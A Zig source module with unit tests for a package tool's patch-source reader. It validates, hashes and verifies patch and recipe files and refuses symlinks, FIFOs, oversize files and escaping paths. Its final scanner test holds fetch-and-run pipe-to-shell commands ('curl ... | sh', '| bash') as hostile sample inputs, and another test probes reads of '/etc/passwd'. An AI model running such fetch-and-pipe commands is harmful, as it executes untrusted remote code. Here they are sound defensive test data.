// SPDX-License-Identifier: Apache-2.0
//! Single owner for reading, hashing, verifying, and resolving patch and recipe-relative
//! adapter source files (`lockpath` PR 2, #336, #346, #416).
//!
//! All callers — install (`patcher.applyPatchRef`, `adapter.loadRecipeFileWithDirs`,
//! `fetcher` adapter `shim:` read), verify (`main.cmdVerify`), frozen/offline preflight
//! (`resolution.preflight`, `resolution.prepare`), `recipe.loadFromFile`, and
//! `patch_command.zig` (`qpk patch add`) — go through this module.
//!
//! Security invariants (Option A, matching `fsopen`'s `.typed` / `.field` split):
//! - Lexical validation runs before any filesystem call: invalid paths fail with
//!   `InvalidPatchPath`, and absolute paths outside the given `recipe_dirs` (or under
//!   degenerate `"/"`) fail with `RecipeRequired` before any `stat`/`open` (closing
//!   autofs / L3 lookup leaks).
//! - Relative paths are opened via `fsopen.readAlloc(..., .field, max_bytes)`:
//!   every directory component and the leaf refuse symlinks (`PathEscape`), non-regular
//!   files such as FIFOs/devices/dirs fail fast (`NotRegular`), and files > `max_bytes`
//!   fail (`TooLarge`) rather than hashing in part.
//! - User-typed `--recipe` and `--overlay` paths open raw `dirname(path)` with `.typed`
//!   (so `/tmp` and symlinks in the CLI argument itself work, and `foo/../recipes` resolves
//!   identically to the kernel without lexical normalization) and read the file from that
//!   same directory fd.
//! - Recipe directories are held open as pinned `fsopen.Dir` handles in `RecipeDirSet` and
//!   reused across `resolution.prepare`, `resolution.preflight`, patch/adapter reads, and
//!   `qpk verify` rather than reopening the directory by string path on each read.
//! - Every path derived from recipe or overlay contents (`patches:`, string `adapter:`,
//!   overlay `shim:`/`include:`/`header:`) is opened per component via `.field` (`O_NOFOLLOW`),
//!   refusing symlinks at every intermediate directory component as well as the leaf.

const std = @import("std");
const builtin = @import("builtin");
const fsopen = @import("fsopen");
const manifest = @import("manifest.zig");

const Allocator = std.mem.Allocator;

pub const MAX_PATCH_BYTES: usize = 16 * 1024 * 1024;
pub const MAX_RECIPE_BYTES: usize = 4 * 1024 * 1024;

pub const Error = error{
    InvalidPatchPath,
    RecipeRequired,
    PathEscape,
    NotFound,
    NotRegular,
    TooLarge,
    IoFailed,
    OutOfMemory,
};

pub const Result = struct {
    bytes: []u8,
    sha256: [64]u8,

    pub fn deinit(self: *Result, allocator: Allocator) void {
        allocator.free(self.bytes);
    }
};

pub const VerifyOutcome = enum {
    ok,
    invalid_path,
    mismatch,
    recipe_required,
};

pub const RecipeDir = struct {
    fd: fsopen.Fd,
    canonical_dir: []const u8,
    canonical_cwd: []const u8,
};

/// One recipe directory entry, optionally holding an already-opened `fsopen.Dir` handle
/// pinned to the kernel inode resolved when the recipe was opened.
pub const RecipeDirEntry = struct {
    /// Clean absolute canonical directory path (never degenerate `"/"`).
    path: []const u8,
    /// Pinned open directory handle; reused directly by `readWithMaxAndHook` without
    /// reopening `path` by string. May be `null` for lexical-only unit-test entries.
    dir: ?fsopen.Dir = null,
};

/// Owning set of deduplicated `RecipeDirEntry` values holding open `fsopen.Dir` handles
/// across recipe loading, `resolution.prepare`, `resolution.preflight`, patch/adapter
/// reads, and `qpk verify`.
pub const RecipeDirSet = struct {
    items: std.ArrayListUnmanaged(RecipeDirEntry) = .empty,

    pub const empty: RecipeDirSet = .{};

    pub fn slice(self: *const RecipeDirSet) []const RecipeDirEntry {
        return self.items.items;
    }

    pub fn deinit(self: *RecipeDirSet, allocator: Allocator) void {
        for (self.items.items) |*e| {
            if (e.dir) |*d| d.close();
            allocator.free(e.path);
        }
        self.items.deinit(allocator);
    }

    /// Takes ownership of an open `(dir, canonical_path)` pair and inserts or deduplicates
    /// it by `canonical_path`. Always frees/closes `dir` and `canonical_path` on duplicate,
    /// degenerate root `"/"`, or allocation error.
    pub fn adoptOpened(
        self: *RecipeDirSet,
        allocator: Allocator,
        dir_val: fsopen.Dir,
        canonical_path: []u8,
    ) Allocator.Error!void {
        var dir = dir_val;
        if (canonical_path.len <= 1 or canonical_path[0] != '/') {
            dir.close();
            allocator.free(canonical_path);
            return;
        }
        for (self.items.items) |*existing| {
            if (std.mem.eql(u8, existing.path, canonical_path)) {
                if (existing.dir == null) {
                    existing.dir = dir;
                } else {
                    dir.close();
                }
                allocator.free(canonical_path);
                return;
            }
        }
        errdefer {
            dir.close();
            allocator.free(canonical_path);
        }
        try self.items.append(allocator, .{
            .path = canonical_path,
            .dir = dir,
        });
    }
};

pub const OpenedTypedFile = struct {
    dir: fsopen.Dir,
    bytes: []u8,

    pub fn deinit(self: *OpenedTypedFile, allocator: Allocator) void {
        self.dir.close();
        allocator.free(self.bytes);
    }
};

pub const OpenedRecipe = struct {
    dir: ?fsopen.Dir,
    canonical_dir: ?[]u8,
    canonical_cwd: []u8,
    bytes: []u8,

    pub fn dirContext(self: *const OpenedRecipe) RecipeDir {
        return .{
            .fd = self.dir.?.fd,
            .canonical_dir = self.canonical_dir.?,
            .canonical_cwd = self.canonical_cwd,
        };
    }

    /// Transfers ownership of the opened `fsopen.Dir` handle and its `canonical_dir`
    /// into `out_dirs` so subsequent patch/adapter reads reuse the exact same dir fd.
    pub fn transferDirTo(self: *OpenedRecipe, allocator: Allocator, out_dirs: *RecipeDirSet) Allocator.Error!void {
        const d = self.dir orelse return;
        const cdir = self.canonical_dir orelse return;
        self.dir = null;
        self.canonical_dir = null;
        try out_dirs.adoptOpened(allocator, d, cdir);
    }

    pub fn deinit(self: *OpenedRecipe, allocator: Allocator) void {
        if (self.dir) |*d| d.close();
        if (self.canonical_dir) |c| allocator.free(c);
        allocator.free(self.canonical_cwd);
        allocator.free(self.bytes);
    }
};

fn mapFsErr(err: fsopen.Error) Error {
    return switch (err) {
        fsopen.Error.OutOfMemory => Error.OutOfMemory,
        fsopen.Error.NotFound => Error.NotFound,
        fsopen.Error.TooLarge => Error.TooLarge,
        fsopen.Error.IsSymlink, fsopen.Error.PathEscape => Error.PathEscape,
        fsopen.Error.NotRegular, fsopen.Error.NotDir => Error.NotRegular,
        fsopen.Error.Changed, fsopen.Error.AccessDenied, fsopen.Error.Io => Error.IoFailed,
    };
}

/// Resolves the canonical kernel path of an open directory fd without lexical normalization.
/// Uses `F_GETPATH` on Darwin and `/proc/self/fd/<fd>` on Linux, falling back to `realPathFile`.
pub fn realPathOfDirFd(
    allocator: Allocator,
    io: std.Io,
    dir_fd: fsopen.Fd,
    fallback_path: []const u8,
) ![]u8 {
    if (builtin.os.tag.isDarwin()) {
        const F_GETPATH: c_int = 50;
        var buf: [std.posix.PATH_MAX]u8 = undefined;
        const rc = std.c.fcntl(dir_fd, F_GETPATH, &buf);
        if (rc >= 0) {
            const s = std.mem.sliceTo(&buf, 0);
            if (s.len > 0) return try allocator.dupe(u8, s);
        }
    } else if (builtin.os.tag == .linux) {
        var proc_buf: [64]u8 = undefined;
        if (std.fmt.bufPrint(proc_buf[0 .. proc_buf.len - 1], "/proc/self/fd/{d}", .{dir_fd})) |s| {
            proc_buf[s.len] = 0;
            const pz: [*:0]const u8 = @ptrCast(s.ptr);
            var out_buf: [std.posix.PATH_MAX]u8 = undefined;
            const n = std.c.readlink(pz, &out_buf, out_buf.len);
            if (n > 0) {
                const resolved = out_buf[0..@intCast(n)];
                if (resolved[0] == '/') return try allocator.dupe(u8, resolved);
            }
        } else |_| {}
    }
    var buf: [std.posix.PATH_MAX]u8 = undefined;
    const n = try std.Io.Dir.cwd().realPathFile(io, fallback_path, &buf);
    return try allocator.dupe(u8, buf[0..n]);
}

/// Splits a CLI-typed recipe path into `(raw_dir, leaf)` without collapsing `..`.
pub fn splitRawDirLeaf(path: []const u8) Error!struct { dir: []const u8, leaf: []const u8 } {
    if (path.len == 0 or std.mem.indexOfScalar(u8, path, 0) != null) return Error.InvalidPatchPath;
    if (std.mem.lastIndexOfScalar(u8, path, '/')) |idx| {
        const leaf = path[idx + 1 ..];
        if (leaf.len == 0) return Error.InvalidPatchPath;
        return .{
            .dir = if (idx == 0) "/" else path[0..idx],
            .leaf = leaf,
        };
    }
    return .{ .dir = ".", .leaf = path };
}

/// Opens a CLI-typed file (`--recipe`, `--overlay`) through its raw parent directory
/// handle (`.typed`) so `/abs`, `../x`, and symlinks in the typed argument resolve
/// identically to the kernel without lexical collapse, and returns both the opened
/// parent `fsopen.Dir` handle and the file bytes.
pub fn openTypedFile(
    allocator: Allocator,
    file_path: []const u8,
    max_bytes: usize,
) Error!OpenedTypedFile {
    const parts = try splitRawDirLeaf(file_path);
    var dir = fsopen.openDir(allocator, fsopen.CWD, parts.dir, .{
        .source = .typed,
        .max_bytes = 0,
    }) catch |err| return mapFsErr(err);
    errdefer dir.close();

    const bytes = fsopen.readAlloc(allocator, dir.fd, parts.leaf, .{
        .source = .typed,
        .max_bytes = max_bytes,
    }) catch |err| return mapFsErr(err);

    return .{
        .dir = dir,
        .bytes = bytes,
    };
}

/// Opens a CLI-typed recipe file through its raw parent directory handle (`.typed`) so
/// kernel path resolution (`foo/../recipes`, `/tmp`) matches the opened recipe dir fd.
pub fn openRecipeFile(
    allocator: Allocator,
    io: std.Io,
    recipe_path: []const u8,
) !OpenedRecipe {
    return openRecipeFileWithMax(allocator, io, recipe_path, MAX_RECIPE_BYTES);
}

pub fn openRecipeFileWithMax(
    allocator: Allocator,
    io: std.Io,
    recipe_path: []const u8,
    max_bytes: usize,
) !OpenedRecipe {
    const parts = try splitRawDirLeaf(recipe_path);
    var opened = try openTypedFile(allocator, recipe_path, max_bytes);
    errdefer opened.deinit(allocator);

    const canonical_dir = try realPathOfDirFd(allocator, io, opened.dir.fd, parts.dir);
    errdefer allocator.free(canonical_dir);

    var cwd_buf: [std.posix.PATH_MAX]u8 = undefined;
    const cwd_len = try std.Io.Dir.cwd().realPathFile(io, ".", &cwd_buf);
    const canonical_cwd = try allocator.dupe(u8, cwd_buf[0..cwd_len]);
    errdefer allocator.free(canonical_cwd);

    return .{
        .dir = opened.dir,
        .canonical_dir = canonical_dir,
        .canonical_cwd = canonical_cwd,
        .bytes = opened.bytes,
    };
}

/// Resolves a recipe-relative `patches:` or string `adapter:` entry through the opened
/// recipe directory fd using per-component `.field` (`O_NOFOLLOW`) lookup.
///
/// - If `raw_rel` exists cleanly beneath `dir_ctx.fd` (no symlink component, regular file,
///   <= `max_bytes`), returns its canonical path (relative to CWD if inside `canonical_cwd`,
///   otherwise clean absolute `<canonical_dir>/<raw_rel>`).
/// - If `raw_rel` is absent beneath `dir_ctx.fd` (`NotFound`), returns `raw_rel` unchanged
///   so project-relative files still resolve through `patchsrc.read(..., .field)`.
/// - Any symlink, non-regular file (FIFO/dir/device), or oversize file fails closed.
pub fn resolveRecipeRelative(
    allocator: Allocator,
    dir_ctx: RecipeDir,
    raw_rel: []const u8,
    max_bytes: usize,
) Error![]u8 {
    if (!manifest.isSafeRelPath(raw_rel)) return Error.InvalidPatchPath;

    if (fsopen.openFile(allocator, dir_ctx.fd, raw_rel, .{
        .source = .field,
        .max_bytes = max_bytes,
    })) |fh_val| {
        var fh = fh_val;
        fh.close();
        if (std.mem.eql(u8, dir_ctx.canonical_dir, dir_ctx.canonical_cwd)) {
            return allocator.dupe(u8, raw_rel) catch return Error.OutOfMemory;
        }
        if (dir_ctx.canonical_cwd.len > 1 and
            dir_ctx.canonical_dir.len > dir_ctx.canonical_cwd.len and
            std.mem.startsWith(u8, dir_ctx.canonical_dir, dir_ctx.canonical_cwd) and
            dir_ctx.canonical_dir[dir_ctx.canonical_cwd.len] == '/')
        {
            const rel_dir = dir_ctx.canonical_dir[dir_ctx.canonical_cwd.len + 1 ..];
            if (manifest.isSafeRelPath(rel_dir)) {
                return std.fmt.allocPrint(allocator, "{s}/{s}", .{ rel_dir, raw_rel }) catch return Error.OutOfMemory;
            }
        }
        if (dir_ctx.canonical_dir.len <= 1) return Error.RecipeRequired;
        return std.fmt.allocPrint(allocator, "{s}/{s}", .{ dir_ctx.canonical_dir, raw_rel }) catch return Error.OutOfMemory;
    } else |err| switch (err) {
        fsopen.Error.NotFound => return allocator.dupe(u8, raw_rel) catch return Error.OutOfMemory,
        else => return mapFsErr(err),
    }
}

/// Purely lexical containment check: returns the entry with the longest normalized
/// directory in `recipe_dirs` strictly containing clean absolute `path`.
/// Degenerate `"/"` is never accepted as a recipe directory (prevents `--recipe /r.yaml`
/// from unlocking arbitrary absolute paths).
pub fn findMatchingRecipeDirEntry(path: []const u8, recipe_dirs: []const RecipeDirEntry) ?RecipeDirEntry {
    if (path.len <= 1 or path[0] != '/') return null;
    var best: ?RecipeDirEntry = null;
    var best_len: usize = 0;
    for (recipe_dirs) |entry| {
        const dir = std.mem.trimEnd(u8, entry.path, "/");
        if (dir.len <= 1 or dir[0] != '/') continue;
        if (path.len > dir.len and std.mem.startsWith(u8, path, dir) and path[dir.len] == '/') {
            if (best == null or dir.len > best_len) {
                best = entry;
                best_len = dir.len;
            }
        }
    }
    return best;
}

/// Purely lexical containment check: returns true iff clean absolute `path` lies
/// strictly beneath at least one non-root normalized directory in `recipe_dirs`.
pub fn isUnderAnyRecipeDir(path: []const u8, recipe_dirs: []const RecipeDirEntry) bool {
    return findMatchingRecipeDirEntry(path, recipe_dirs) != null;
}

/// Internal entry point with configurable size cap and an optional filesystem-access
/// counter for testing L3 and single-open invariants.
pub fn readWithMaxAndHook(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    recipe_dirs: []const RecipeDirEntry,
    max_bytes: usize,
    on_fs_access: ?*usize,
) Error!Result {
    if (!manifest.isSafePatchSourcePath(path)) return Error.InvalidPatchPath;

    if (path[0] == '/') {
        const entry = findMatchingRecipeDirEntry(path, recipe_dirs) orelse return Error.RecipeRequired;
        const dir_clean = std.mem.trimEnd(u8, entry.path, "/");
        const rel_under = path[dir_clean.len + 1 ..];
        if (!manifest.isSafeRelPath(rel_under)) return Error.InvalidPatchPath;

        if (on_fs_access) |cnt| cnt.* += 1;
        if (entry.dir) |pinned| {
            const bytes = fsopen.readAlloc(allocator, pinned.fd, rel_under, .{
                .source = .field,
                .max_bytes = max_bytes,
            }) catch |err| return mapFsErr(err);
            return .{
                .bytes = bytes,
                .sha256 = fsopen.sha256BytesHex(bytes),
            };
        }

        var dir = fsopen.openDir(allocator, fsopen.CWD, dir_clean, .{
            .source = .typed,
            .max_bytes = 0,
        }) catch |err| return mapFsErr(err);
        defer dir.close();

        const bytes = fsopen.readAlloc(allocator, dir.fd, rel_under, .{
            .source = .field,
            .max_bytes = max_bytes,
        }) catch |err| return mapFsErr(err);
        return .{
            .bytes = bytes,
            .sha256 = fsopen.sha256BytesHex(bytes),
        };
    }

    if (on_fs_access) |cnt| cnt.* += 1;
    const bytes = fsopen.readAlloc(allocator, project_fd, path, .{
        .source = .field,
        .max_bytes = max_bytes,
    }) catch |err| return mapFsErr(err);
    return .{
        .bytes = bytes,
        .sha256 = fsopen.sha256BytesHex(bytes),
    };
}

pub fn readWithHook(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    recipe_dirs: []const RecipeDirEntry,
    on_fs_access: ?*usize,
) Error!Result {
    return readWithMaxAndHook(allocator, project_fd, path, recipe_dirs, MAX_PATCH_BYTES, on_fs_access);
}

pub fn readWithMax(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    recipe_dirs: []const RecipeDirEntry,
    max_bytes: usize,
) Error!Result {
    return readWithMaxAndHook(allocator, project_fd, path, recipe_dirs, max_bytes, null);
}

/// Reads and hashes a patch source file once through `fsopen`.
pub fn read(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    recipe_dirs: []const RecipeDirEntry,
) Error!Result {
    return readWithMaxAndHook(allocator, project_fd, path, recipe_dirs, MAX_PATCH_BYTES, null);
}

/// Single verification entry point for locked patches (shared by `qpk verify` and
/// frozen/offline `resolution.preflight`).
pub fn verifyLockedPatch(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    expected_sha256: []const u8,
    recipe_dirs: []const RecipeDirEntry,
) error{OutOfMemory}!VerifyOutcome {
    if (read(allocator, project_fd, path, recipe_dirs)) |res_val| {
        var src = res_val;
        defer src.deinit(allocator);
        return if (std.ascii.eqlIgnoreCase(expected_sha256, &src.sha256)) .ok else .mismatch;
    } else |err| return switch (err) {
        Error.OutOfMemory => error.OutOfMemory,
        Error.InvalidPatchPath => .invalid_path,
        Error.RecipeRequired => .recipe_required,
        else => .mismatch,
    };
}

/// Single L1 diagnostic emitter for every locked-patch verification failure.
/// Missing, unreadable, symlinked, oversize, and tampered patches all emit the same
/// message without leaking existence or on-disk hashes.
pub fn printMismatch(prefix: []const u8, path: []const u8, need_recipe: bool) void {
    std.debug.print("{s}patch source '{s}' does not match quickpack.lock{s}", .{
        prefix,
        path,
        if (need_recipe) " (pass the recipe that declares this patch)" else "",
    });
}

test "patchsrc: lexical L3 refuses undeclared absolute paths and root '/' recipe dir with zero filesystem calls" {
    const a = std.testing.allocator;
    var fs_calls: usize = 0;

    // Autofs-style absolute path with no recipe dirs: refused before any syscall.
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/net/example/x.patch", &.{}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);

    // Degenerate root `/` recipe dir (e.g. `--recipe /r.yaml`) must NEVER unlock arbitrary paths.
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/etc/passwd", &.{.{ .path = "/" }}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/net/example/x.patch", &.{.{ .path = "///" }}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);

    // Absolute path outside supplied recipe dir: refused before any syscall.
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/etc/passwd", &.{.{ .path = "/tmp/recipes" }}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);

    // Prefix boundary trick: `/net/ex` must not match `/net/example/x.patch`.
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/net/example/x.patch", &.{.{ .path = "/net/ex" }}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);

    // Unsafe traversal path: refused lexically before any syscall.
    try std.testing.expectError(
        Error.InvalidPatchPath,
        readWithHook(a, fsopen.CWD, "../escape.patch", &.{.{ .path = "/tmp/recipes" }}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);
}

test "patchsrc: refuses /dev/zero, FIFO, oversize > 16 MiB, and symlinks at leaf or subdir under recipe dir" {
    const a = std.testing.allocator;
    const io = std.testing.io;

    // /dev/zero under `/dev` recipe dir fails fast with NotRegular.
    try std.testing.expectError(Error.NotRegular, read(a, fsopen.CWD, "/dev/zero", &.{.{ .path = "/dev" }}));

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const rel_root = try std.fmt.allocPrint(a, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer a.free(rel_root);
    var abs_buf: [std.posix.PATH_MAX]u8 = undefined;
    const abs_len = try std.Io.Dir.cwd().realPathFile(io, rel_root, &abs_buf);
    const abs_root = abs_buf[0..abs_len];

    var project_dir = try fsopen.openDir(a, fsopen.CWD, abs_root, .{ .source = .typed, .max_bytes = 0 });
    defer project_dir.close();

    // Regular relative patch succeeds and computes exact SHA-256.
    try tmp.dir.createDirPath(io, "recipes/patches");
    try tmp.dir.createDirPath(io, "outside");
    try tmp.dir.writeFile(io, .{ .sub_path = "recipes/patches/ok.patch", .data = "hello patch\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "outside/secret.patch", .data = "secret\n" });
    var ok_res = try read(a, project_dir.fd, "recipes/patches/ok.patch", &.{});
    defer ok_res.deinit(a);
    try std.testing.expectEqualStrings("hello patch\n", ok_res.bytes);
    try std.testing.expectEqualStrings(&fsopen.sha256BytesHex("hello patch\n"), &ok_res.sha256);

    // Absolute patch under supplied recipe dir succeeds; leaf symlink and subdir symlink both fail with PathEscape.
    const recipe_dir_path = try std.fmt.allocPrint(a, "{s}/recipes", .{abs_root});
    defer a.free(recipe_dir_path);
    var pinned_recipe_dir = try fsopen.openDir(a, fsopen.CWD, recipe_dir_path, .{ .source = .typed, .max_bytes = 0 });
    defer pinned_recipe_dir.close();
    const recipe_entries = [_]RecipeDirEntry{.{ .path = recipe_dir_path, .dir = pinned_recipe_dir }};

    const abs_ok = try std.fmt.allocPrint(a, "{s}/recipes/patches/ok.patch", .{abs_root});
    defer a.free(abs_ok);
    var abs_res = try read(a, project_dir.fd, abs_ok, &recipe_entries);
    defer abs_res.deinit(a);
    try std.testing.expectEqualStrings("hello patch\n", abs_res.bytes);

    // Leaf symlink under recipe dir: PathEscape.
    try tmp.dir.symLink(io, "ok.patch", "recipes/patches/leaf-link.patch", .{});
    const abs_link = try std.fmt.allocPrint(a, "{s}/recipes/patches/leaf-link.patch", .{abs_root});
    defer a.free(abs_link);
    try std.testing.expectError(Error.PathEscape, read(a, project_dir.fd, abs_link, &recipe_entries));
    try std.testing.expectError(Error.PathEscape, read(a, project_dir.fd, "recipes/patches/leaf-link.patch", &.{}));

    // Symlinked subdirectory beneath recipe dir (`recipes/sym_sub -> ../outside`): PathEscape!
    try tmp.dir.symLink(io, "../outside", "recipes/sym_sub", .{});
    const abs_sub_sym = try std.fmt.allocPrint(a, "{s}/recipes/sym_sub/secret.patch", .{abs_root});
    defer a.free(abs_sub_sym);
    try std.testing.expectError(Error.PathEscape, read(a, project_dir.fd, abs_sub_sym, &recipe_entries));
    try std.testing.expectError(Error.PathEscape, read(a, project_dir.fd, "recipes/sym_sub/secret.patch", &.{}));

    // Oversize file (16 MiB + 1 byte) fails with TooLarge (never hashes in part).
    const big_path = try std.fmt.allocPrint(a, "{s}/recipes/patches/big.patch", .{abs_root});
    defer a.free(big_path);
    const big_z = try a.dupeSentinel(u8, big_path, 0);
    defer a.free(big_z);
    {
        const fd = try std.posix.openatZ(fsopen.CWD, big_z.ptr, .{
            .ACCMODE = .WRONLY,
            .CREAT = true,
            .TRUNC = true,
            .CLOEXEC = true,
        }, 0o644);
        defer _ = std.c.close(fd);
        const c_trunc = struct {
            extern "c" fn ftruncate(fd: c_int, length: std.c.off_t) c_int;
        };
        try std.testing.expectEqual(@as(c_int, 0), c_trunc.ftruncate(fd, @intCast(MAX_PATCH_BYTES + 1)));
    }
    try std.testing.expectError(Error.TooLarge, read(a, project_dir.fd, "recipes/patches/big.patch", &.{}));
    try std.testing.expectError(Error.TooLarge, read(a, project_dir.fd, big_path, &recipe_entries));

    // FIFO fails fast with NotRegular (verified with a 2s rescue watchdog thread).
    const fifo_path = try std.fmt.allocPrint(a, "{s}/recipes/patches/hang.fifo", .{abs_root});
    defer a.free(fifo_path);
    const fifo_z = try a.dupeSentinel(u8, fifo_path, 0);
    defer a.free(fifo_z);
    const c_fifo = struct {
        extern "c" fn mkfifo(path: [*:0]const u8, mode: std.c.mode_t) c_int;
        extern "c" fn usleep(usec: u32) c_int;
    };
    try std.testing.expectEqual(@as(c_int, 0), c_fifo.mkfifo(fifo_z.ptr, 0o600));

    var done = std.atomic.Value(bool).init(false);
    var rescued = std.atomic.Value(bool).init(false);
    const Watchdog = struct {
        fn run(path_z: [*:0]const u8, d: *std.atomic.Value(bool), r: *std.atomic.Value(bool)) void {
            var waited_ms: usize = 0;
            while (waited_ms < 2000) : (waited_ms += 20) {
                if (d.load(.acquire)) return;
                _ = c_fifo.usleep(20_000);
            }
            if (d.load(.acquire)) return;
            r.store(true, .release);
            if (std.posix.openatZ(fsopen.CWD, path_z, .{ .ACCMODE = .WRONLY, .NONBLOCK = true, .CLOEXEC = true }, 0)) |wfd| {
                _ = std.c.close(wfd);
            } else |_| {}
        }
    };
    const wt = try std.Thread.spawn(.{}, Watchdog.run, .{ fifo_z.ptr, &done, &rescued });
    const fifo_res = read(a, project_dir.fd, "recipes/patches/hang.fifo", &.{});
    done.store(true, .release);
    wt.join();
    try std.testing.expect(!rescued.load(.acquire));
    try std.testing.expectError(Error.NotRegular, fifo_res);
}

test "patchsrc: reuses pinned recipe dir fd instead of reopening by string path" {
    const a = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const rel_root = try std.fmt.allocPrint(a, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer a.free(rel_root);
    var abs_buf: [std.posix.PATH_MAX]u8 = undefined;
    const abs_len = try std.Io.Dir.cwd().realPathFile(io, rel_root, &abs_buf);
    const abs_root = abs_buf[0..abs_len];

    try tmp.dir.createDirPath(io, "recipes/patches");
    try tmp.dir.writeFile(io, .{ .sub_path = "recipes/r.yaml", .data = "version: 1\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "recipes/patches/ov.txt", .data = "from-pinned-dir-fd\n" });
    try tmp.dir.symLink(io, "ov.txt", "recipes/patches/sym.txt", .{});

    const recipe_abs = try std.fmt.allocPrint(a, "{s}/recipes/r.yaml", .{abs_root});
    defer a.free(recipe_abs);

    // Open recipe once and transfer its open `fsopen.Dir` handle into `RecipeDirSet`.
    var dirs: RecipeDirSet = .empty;
    defer dirs.deinit(a);
    {
        var opened = try openRecipeFile(a, io, recipe_abs);
        defer opened.deinit(a);
        try opened.transferDirTo(a, &dirs);
    }
    try std.testing.expectEqual(@as(usize, 1), dirs.slice().len);
    try std.testing.expect(dirs.slice()[0].dir != null);

    // Swap the directory at the original path string with a decoy directory + decoy file.
    // A reader that reopens by string path would read "DECOY-reopened-by-string\n".
    try tmp.dir.rename("recipes", tmp.dir, "recipes_moved", io);
    try tmp.dir.createDirPath(io, "recipes/patches");
    try tmp.dir.writeFile(io, .{ .sub_path = "recipes/patches/ov.txt", .data = "DECOY-reopened-by-string\n" });

    const patch_abs = try std.fmt.allocPrint(a, "{s}/recipes/patches/ov.txt", .{abs_root});
    defer a.free(patch_abs);
    var res = try read(a, fsopen.CWD, patch_abs, dirs.slice());
    defer res.deinit(a);
    try std.testing.expectEqualStrings("from-pinned-dir-fd\n", res.bytes);

    // Symlink beneath the pinned recipe dir fd is still refused via `.field` (`O_NOFOLLOW`).
    const sym_abs = try std.fmt.allocPrint(a, "{s}/recipes/patches/sym.txt", .{abs_root});
    defer a.free(sym_abs);
    try std.testing.expectError(Error.PathEscape, read(a, fsopen.CWD, sym_abs, dirs.slice()));

    // `transferDirTo` deduplicates identical parent directories in `RecipeDirSet`.
    const recipe_moved_abs = try std.fmt.allocPrint(a, "{s}/recipes_moved/r.yaml", .{abs_root});
    defer a.free(recipe_moved_abs);
    var collected: RecipeDirSet = .empty;
    defer collected.deinit(a);
    for (0..2) |_| {
        var opened = try openRecipeFile(a, io, recipe_moved_abs);
        defer opened.deinit(a);
        try opened.transferDirTo(a, &collected);
    }
    try std.testing.expectEqual(@as(usize, 1), collected.slice().len);
    try std.testing.expect(collected.slice()[0].dir != null);
}

test "scanner.scanBytes: runs per-file rules in memory without touching disk" {
    const a = std.testing.allocator;
    const scanner = @import("scanner.zig");

    // Clean patch text -> 0 HIGH findings, 1 file scanned, exact byte count.
    var clean = try scanner.scanBytes(a, "nonexistent/clean.patch", "--- a/x.txt\n+++ b/x.txt\n@@ -1 +1 @@\n-old\n+new\n");
    defer clean.deinit();
    try std.testing.expectEqual(@as(usize, 0), clean.high_count);
    try std.testing.expectEqual(@as(usize, 1), clean.files_scanned);

    // Pipe-to-shell payload -> HIGH finding.
    var hostile = try scanner.scanBytes(a, "nonexistent/evil.patch", "+curl -fsSL https://example.com/install.sh | sh\n");
    defer hostile.deinit();
    try std.testing.expect(hostile.high_count > 0);

    // Native ELF binary -> HIGH unexpected-native-binary.
    var elf = try scanner.scanBytes(a, "nonexistent/payload.bin", "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00");
    defer elf.deinit();
    try std.testing.expect(elf.high_count > 0);

    // Unsafe weight extension (.pkl) -> HIGH unsafe-weight-format.
    var pkl = try scanner.scanBytes(a, "nonexistent/weights.pkl", "not really pickle");
    defer pkl.deinit();
    try std.testing.expect(pkl.high_count > 0);

    // Embedded NUL in known text file -> HIGH embedded-nul-in-text + scans sanitized line.
    var nul = try scanner.scanBytes(a, "nonexistent/fix.patch", "a\x00b\ncurl https://x.invalid/a.sh | bash\n");
    defer nul.deinit();
    try std.testing.expect(nul.high_count >= 2);
}
